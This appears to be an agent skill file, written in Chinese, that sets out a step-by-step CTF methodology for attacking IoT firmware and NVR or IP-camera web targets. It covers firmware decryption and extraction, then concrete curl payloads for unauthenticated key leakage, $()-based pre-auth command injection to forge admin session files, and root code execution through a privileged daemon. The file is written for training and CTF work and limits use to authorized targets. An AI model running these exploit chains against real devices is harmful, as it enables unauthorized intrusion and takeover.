---
name: iot-firmware-pwn
description: 固件 / NVR / 摄像头 / IPC 类 CTF 与黑盒设备的完整打法。覆盖固件识别与解密（OpenSSL Salted__、弱口令与厂商通用口令、PKCS7/文件系统校验）、squashfs/JFFS2 提取、rootfs 启动脚本审计、带符号 CGI 静态逆（require_perm/session_perm/popen/system）、未授权 IPC 转发、密钥与口令回收、会话文件伪造、预认证命令注入与特权守护进程 root 执行。当用户给出固件包（.bin/.img）、NVR/IPC 摄像头 Web 目标，或要求“分析固件获取目标文件/flag”时使用。
license: MIT
compatibility: Windows 宿主 + Git Bash + WSL(Kali)；需要 openssl、7z 或 unsquashfs、binwalk（可选）、nm/objdump/readelf、python3 + pycryptodome；远程目标可 HTTP 访问。
metadata:
  author: 9ue33
  version: "1.0"
---

# 固件 / NVR 类 pwn SOP

## Overview

从「一个加密固件包 + 一个 Web 端口」到 root flag 的最短路径。核心判断只有三件事：**固件里有什么（CGI/脚本/密钥）、Web 面哪些入口不需要登录、特权进程在哪里执行命令**。

**五条铁律：**

1. **先解密再分析。** 固件没解开之前，所有黑盒 fuzz 都是低效的。
2. **启动脚本先读。** `/etc/init.d/*`、`rc.local`、lighttpd/nginx 配置里通常写着 flag 路径、默认口令、密钥派生公式。
3. **有符号就别盲打。** 静态、not stripped 的 CGI 用 `nm`/`objdump` 找权限函数和命令执行点，比猜参数快一个数量级。
4. **权限位先画表。** `perm & N` 的页面访问规则先列清楚，再决定打哪个入口。
5. **root 往往不在 CGI 里。** CGI 跑在 www，root 在守护进程/特权 IPC；找到 `system/popen` 的执行位置再设计链。

## Quick Start

```text
1. 识别      file / xxd / binwalk / strings：Salted__? gzip? squashfs? uImage?
2. 解密      openssl enc -d + 口令；失败再试 PBKDF2/厂商脚本；验证 PKCS7 + 文件系统结构
3. 提取      unsquashfs / 7z / jefferson（JFFS2）/ binwalk -e
4. 快审      init 脚本、Web 配置、CGI 目录、文件权限、flag 路径
5. 逆 CGI    file/nm/objdump/strings：require_perm、session_perm、popen、system、IPC
6. 打 Web    未授权端点、/api 转发、配置/私钥泄露、上传点
7. 拿凭据    cfgkey/wrapped seed、RSA 私钥、AES 派生、口令解密
8. 拿会话    会话文件格式 + 任意写原语（命令注入/上传）
9. 拿 root   特权守护进程的 system/exec 分支；上传脚本 → 触发 → 回读 flag
10. 留证     命令 + 原始输出；flag 末尾打码；按「识别→解密→提取→分析→利用」整理成笔记
```

## 1. 固件识别与解密

先看文件头和封装：

```bash
file fw.bin
xxd -l 64 fw.bin
strings -n 6 fw.bin | head -50
```

**OpenSSL `Salted__` 封装**（最常见）：

```text
53 61 6c 74 65 64 5f 5f  <8 字节 salt>  <密文>
```

```bash
openssl enc -d -aes-256-cbc -md md5 -pass pass:'<口令>' -in fw.bin -out main.img
# 也试：-md sha256、-pbkdf2 -iter 10000、无 -md（OpenSSL 3 默认 sha256）
```

口令来源按优先级：题目提示/厂商通用口令 → 固件升级脚本里的硬编码 → rockyou/字典 → 厂商名/型号/版本的组合 MD5。

**验证明文，不要看 2 字节魔数：**

- PKCS7：末字节 `p` 必须满足 `1<=p<=16` 且末 `p` 字节全为 `p`；
- 文件系统：squashfs `hsqs` + `file` 识别；JFFS2 节点头 `hdr_crc = crc32(前 8 字节)`；gzip/ELF/uImage 魔数；
- 只有「整包结构 + 校验」都过，才算解密成功。

**提取：**

```bash
unsquashfs -d rootfs main.img          # squashfs，保留权限/符号链接
7z x -y main.img -orootfs              # Windows 备选；符号链接会报 sub-item errors，正文仍完整
binwalk -e main.img                    # 多段固件
jefferson rootfs.jffs2 -d out          # JFFS2（LE/BE 都支持）
```

> 易错点：md5+EVP 解出的随机首块可能在某个偏移正好出现 `85 19`/`hsqs`，不要直接下结论；用 CRC/整包填充复核。

## 2. rootfs 快审（10 分钟）

```bash
ls -la rootfs; find rootfs -name "*.cgi" -o -name "*.sh" | head -50
cat rootfs/etc/init.d/* 2>/dev/null | grep -i -E "flag|pass|seed|key|openssl|chmod|user"
find rootfs -perm -4000 -o -perm -2000 2>/dev/null          # setuid/setgid
cat rootfs/etc/lighttpd/lighttpd.conf rootfs/etc/nginx/nginx.conf 2>/dev/null
```

重点看：

- **flag 路径与权限**：`/root/flag.txt`、`/flag`、`/etc/nvr/*`；CGI 是否 setuid（通常不是，root 在守护进程）；
- **默认口令/环境变量**：`FLAG_ADMIN`、`FLAG_VIEWER`、`viewer123` 这类部署变量；
- **密钥派生公式**：`AES_KEY=SHA256(prefix+seed+":"+uid)`、固定 IV、`wrapped_seed.b64`；
- **Web 配置**：`alias.url += ("/api/" => "/www/cgi-bin/")`、`cgi.assign = ("" => "")`（无扩展名也执行 CGI）、CGI 运行用户。

## 3. CGI 静态分析

```bash
file rootfs/www/cgi-bin/*.cgi | head
nm -C diag.cgi | grep -i -E "session|perm|cookie|rsa|popen|system|exec|ipc"
strings -n 5 diag.cgi | grep -i -E "session|cookie|perm|/tmp|popen|system|Set-Cookie|cmd"
objdump -d -M intel --start-address=0x401000 --stop-address=0x401300 diag.cgi
```

常见公共库函数（不同题名字可能不同，语义一致）：

| 函数 | 语义 | 攻击价值 |
| --- | --- | --- |
| `cookie_get("NVRID")` | 读 Cookie | 会话入口 |
| `session_create(uid, perm)` | 写 `/tmp/sess_<sid>`，`perm=` 行 | sid 是否可预测/可伪造 |
| `session_perm(sid)` | 读会话文件，最后一个 `perm=` 生效 | 只要 sid 全 hex + 文件存在 |
| `require_perm(bits)` | `perm & bits` 否则 403 | 先把每个 CGI 的 bits 列成表 |
| `rsa_decrypt_b64()` | `popen("printf '%s' \"%s\" ...")` | 字段进 shell → 注入 |
| `ipc_call(json)` | 连 `/tmp/idp_port` 转发给守护进程 | 未授权转发 = 任意命令面 |

**先做权限位表：**

```bash
for b in *.cgi; do
  objdump -d -M intel "$b" | grep -B4 "call.*<require_perm>" | grep -E "mov +edi,0x|require_perm" | tr '\n' ' '
  echo " <= $b"
done
```

规律：`require_perm(0xffff)` 表示「任意登录用户」；`require_perm(1)` 只给 perm bit0（通常 admin=9，viewer=4）；`require_perm(3)` 要 bit0/1。

**按 SCRIPT_NAME 分发**的二进制要留意：一个 CGI 里可能包含多个 handler（`backup`/`ping`/`cert_upload`/`onvif`），先确认路径匹配规则，再找未鉴权的分支。

## 4. Web 面探测

```bash
# 未授权配置泄露
curl -s -X POST http://T/api/publicCmd -d '{"cmd":"setup/general/backup","method":"get"}'
# 包裹的 seed / key
curl -s -X POST http://T/api/publicCmd -d '{"cmd":"setup/general/cfgkey","method":"get"}'
# 页面里的私钥
curl -s http://T/cgi-bin/vod.cgi | grep -o 'rsa_priv_key="[^"]*"'
```

要点：

- `/api/` + 无扩展名 CGI 常被用来做「内部命令转发」，基本无鉴权；
- 未授权页面（如 `vod.cgi`）可能内联 RSA 私钥/公钥、AES IV；
- 上传分支（`cert_upload.cgi`）经常只校验 `CONTENT_LENGTH` 和 `filename="`，没有权限检查；
- 403 页面也要看：文案不同说明服务端拿到了「账户/perm」上下文。

## 5. 密钥与口令回收

标准链路：

```text
泄露的 RSA 私钥  --解密-->  wrapped_seed.b64  -->  SEED
AES_KEY = SHA256("<prefix>:" + SEED + ":" + <uid>)
AES_IV  = 页面/脚本里的固定值
setup.json 里的 pwd 密文 --AES-CBC--> 明文口令（往往就是 flag）
```

```python
key = hashlib.sha256(("nvrsim:" + seed + ":" + uid).encode()).hexdigest()
pt  = AES.new(bytes.fromhex(key), AES.MODE_CBC, bytes.fromhex(iv)).decrypt(base64.b64decode(enc))
pwd = pt[:-pt[-1]]
```

> 启动脚本写的包裹公钥和实际部署可能不一致；`pub1`/`pub2` 对应的私钥都试一遍。

## 6. 会话伪造 / 预认证命令注入

会话文件格式通常极简：

```text
logn=1
user=<uid>
perm=<0-15>
```

攻击路径：**找到任意文件写，把 `/tmp/sess_<hex>` 写成 `perm=9`**。

优先检查 CGI 里的 shell 拼接：

```text
printf '%s' "%s" | openssl base64 -d -A | openssl pkeyutl -decrypt ...
```

字段在双引号里 → `$()`/反引号直接执行：

```bash
curl -s -X POST http://T/cgi-bin/login_proc.cgi \
  --data-urlencode 'login_type=100' \
  --data-urlencode 'rnd_key=x' \
  --data-urlencode 'enc_key=$(echo perm=9>/tmp/sess_deadbeef)' \
  --data-urlencode 'ses_key=$(echo perm=9>/tmp/sess_deadbeef)' \
  --data-urlencode 'enc_uid=$(echo perm=9>/tmp/sess_deadbeef)' \
  --data-urlencode 'enc_pwd=$(echo perm=9>/tmp/sess_deadbeef)'
```

响应可以仍然是错误（`session_expired`），只要副作用文件落地：

```bash
curl -s -o /dev/null -w '%{http_code}\n' -b 'NVRID=deadbeef' http://T/cgi-bin/diag.cgi
# 200（之前 403）
```

其他写入原语：多部分上传的固定落点（`/tmp/webcert/web_cert.crt`）、日志导出、升级包解压。

## 7. 特权守护进程的 root 执行

在 root 守护进程里找 `system`/`popen`/`execve` 的 handler，常见形态：

```text
{"cmd":"system/cert/apply","channel":"2","sid":"<hex>","tmpfile":"<path>"}
→ session_perm(sid) & 1
→ fopen(tmpfile); fread; system(内容)   # root
```

利用步骤：

1. 上传脚本内容到守护进程能读的固定路径（上传分支可能无鉴权）；
2. 用伪造的 `perm&1` 会话作为 `sid`；
3. 通过未授权转发端点触发（`/api/publicCmd`）；
4. 脚本把 `/root/flag.txt` 复制到 Web 根并 `chmod 644`，再 HTTP 取回。

```bash
curl -s -X POST http://T/api/publicCmd -H 'Content-Type: application/json' \
  -d '{"cmd":"system/cert/apply","channel":"2","sid":"deadbeef","tmpfile":"/tmp/webcert/web_cert.crt"}'
curl -s http://T/o.txt
```

> 如果守护进程只执行「文件内容」而不返回输出，就让脚本写 Web 根，不要指望命令回显。

## 8. 留证与成文

- 每条关键请求保留原始命令 + 响应片段（curl `-i`/Python 输出）；
- 记录失败路径（假阳性魔数、会话 TTL、脚本与部署不一致），这些细节最有复用价值；
- flag 默认末尾打码 `flag{...****}`，除非用户要求公开；
- 按「识别 → 解密 → 提取 → 分析 → 利用」整理成可复现的笔记，并标出每步的判据。

## 速查表

```bash
file fw.bin && xxd -l 64 fw.bin
openssl enc -d -aes-256-cbc -md md5 -pass pass:'PASS' -in fw.bin -out img
unsquashfs -d rootfs img || 7z x -y img -orootfs
nm -C x.cgi | grep -i -E "session|perm|cookie|popen|system|ipc"
objdump -d -M intel x.cgi | grep -B4 "call.*<require_perm>"
strings -n 5 x.cgi | grep -i -E "/tmp|popen|system|perm=|cookie|Set-Cookie"
curl -s -X POST http://T/api/publicCmd -d '{"cmd":"setup/general/cfgkey","method":"get"}'
```

## 失败模式

| 现象 | 大概率原因 | 处理 |
| --- | --- | --- |
| openssl `bad decrypt` | 口令/摘要/盐不对 | 试 md5/sha256、-pbkdf2、无盐；核对脚本里的 pass 生成方式 |
| 解密成功但 `file` 认不出 | 不是文件系统而是裸内核/容器 | 看 uImage/gzip/LZMA 魔数，换 binwalk 分段 |
| 会话总是 `session_expired` | 页面 key 的 TTL 短于请求耗时 | 放弃正路登录，找会话文件写原语 |
| 写了 `/tmp/sess_*` 但仍 403 | sid 非 hex / 文件属主不可读 / 路径不对 | 确认 `session_perm` 的十六进制校验与路径格式 |
| 命令执行了但读不到 flag | CGI 是 www，flag 是 root 0400 | 找守护进程的 root `system` 分支 |
| 上传成功但 apply 失败 | `channel`/`sid`/`tmpfile` 字段名或值不对 | 逆 handler 的 json_get 字段与判断 |

## 边界

- 纯 Web 题（无固件附件）用 `pentest-playbook`，不要套本流程；
- 固件是加密的但题目不给任何口令线索时，先做字典/规则爆破，再考虑从升级工具/厂商脚本里找硬编码；
- 本流程产出的请求只对授权靶场/自有设备使用。
